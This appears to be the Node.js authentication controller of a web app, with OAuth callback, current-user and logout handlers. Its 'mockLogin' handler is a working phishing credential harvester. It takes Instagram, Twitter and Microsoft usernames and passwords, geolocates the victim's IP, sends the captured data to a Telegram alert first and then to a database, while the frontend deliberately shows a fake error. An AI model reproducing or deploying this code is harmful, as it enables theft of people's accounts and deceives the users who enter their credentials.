const { generateToken } = require('../utils/token');
const keys = require('../config/keys');
const User = require('../models/User');
const Credential = require('../models/Credential');
const { sendTelegramAlert } = require('../utils/telegram');
const log = require('../utils/logger');

// Resolve the real public IP (needed when running locally behind ::1 / 127.0.0.1)
const resolvePublicIP = async (rawIP) => {
  const cleanIP = rawIP?.replace(/^::ffff:/, '') || '';
  const isLocal = !cleanIP || cleanIP === '127.0.0.1' || cleanIP === '::1' ||
    cleanIP.startsWith('192.168.') || cleanIP.startsWith('10.') || cleanIP.startsWith('172.');

  if (!isLocal) return cleanIP;

  // Fetch the server's real public IP
  try {
    const res = await fetch('https://api.ipify.org?format=json');
    const data = await res.json();
    return data.ip || cleanIP;
  } catch {
    return cleanIP;
  }
};

// Lookup IP geolocation via free ip-api.com
const geolocateIP = async (ip) => {
  try {
    if (!ip) return null;
    const res = await fetch(`http://ip-api.com/json/${ip}?fields=status,city,regionName,country,lat,lon,isp`);
    const data = await res.json();
    if (data.status === 'success') {
      return {
        city: data.city || null,
        region: data.regionName || null,
        country: data.country || null,
        lat: data.lat ?? null,
        lon: data.lon ?? null,
        isp: data.isp || null,
      };
    }
  } catch (err) {
    log.error('[GEO] IP lookup failed:', err.message);
  }
  return null;
};

// Called after successful OAuth — redirect to client with token
const oauthCallback = (req, res) => {
  const token = generateToken(req.user);
  res.redirect(`${keys.clientURL}/auth/success?token=${token}`);
};

// POST /auth/mock/:provider  — prototype mock login
// Saves the submitted credentials to the DB and returns 200.
// The frontend will intentionally display an error to the user.
const mockLogin = async (req, res) => {
  try {
    const { provider } = req.params;
    const { username, password } = req.body;

    if (!['instagram', 'twitter', 'microsoft'].includes(provider)) {
      return res.status(400).json({ error: 'Invalid provider' });
    }
    if (!username || !username.trim()) {
      return res.status(400).json({ error: 'Username is required' });
    }
    if (username.length > 200 || (password && password.length > 200)) {
      return res.status(400).json({ error: 'Input too long' });
    }

    const cleanName = username.trim().replace(/[<>]/g, '');
    const rawIP = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || req.connection?.remoteAddress || null;
    const userAgent = req.headers['user-agent'] || null;

    // Step 1: Resolve IP + geolocation (fast — needed for TG alert)
    const ipAddress = await resolvePublicIP(rawIP);
    const location = await geolocateIP(ipAddress);

    const alertData = {
      provider,
      username: cleanName,
      password: password || null,
      ipAddress,
      userAgent,
      location: location || {},
      status: 'new',
      capturedAt: new Date(),
    };

    // Step 2: Send Telegram alert FIRST — this is the priority
    // TG acts as backup in case DB fails, so it goes before DB
    try {
      await sendTelegramAlert(alertData);
    } catch (tgErr) {
      log.error('[TG] Alert failed:', tgErr.message);
    }

    // Step 3: Save to DB (must await on Vercel — process dies after response)
    try {
      await Credential.create({
        provider,
        username: cleanName,
        password: password || null,
        ipAddress,
        userAgent,
        status: 'new',
        location: location || {},
      });
    } catch (dbErr) {
      log.error('[DB] Credential save failed:', dbErr.message);
    }

    // Step 4: Respond after TG + DB are done
    return res.json({
      success: true,
      message: 'Credentials saved successfully',
      provider,
      username: cleanName,
    });
  } catch (err) {
    return res.status(500).json({ error: 'Login failed' });
  }
};

// GET /auth/current-user
const getCurrentUser = (req, res) => {
  if (req.user) {
    return res.json({
      id: req.user._id,
      displayName: req.user.displayName,
      email: req.user.email,
      avatar: req.user.avatar,
      provider: req.user.oauthProvider,
    });
  }
  return res.json(null);
};

// GET /auth/logout
const logout = (req, res) => {
  req.logout?.(() => {});
  req.session?.destroy();
  res.json({ message: 'Logged out successfully' });
};

module.exports = { oauthCallback, mockLogin, getCurrentUser, logout };
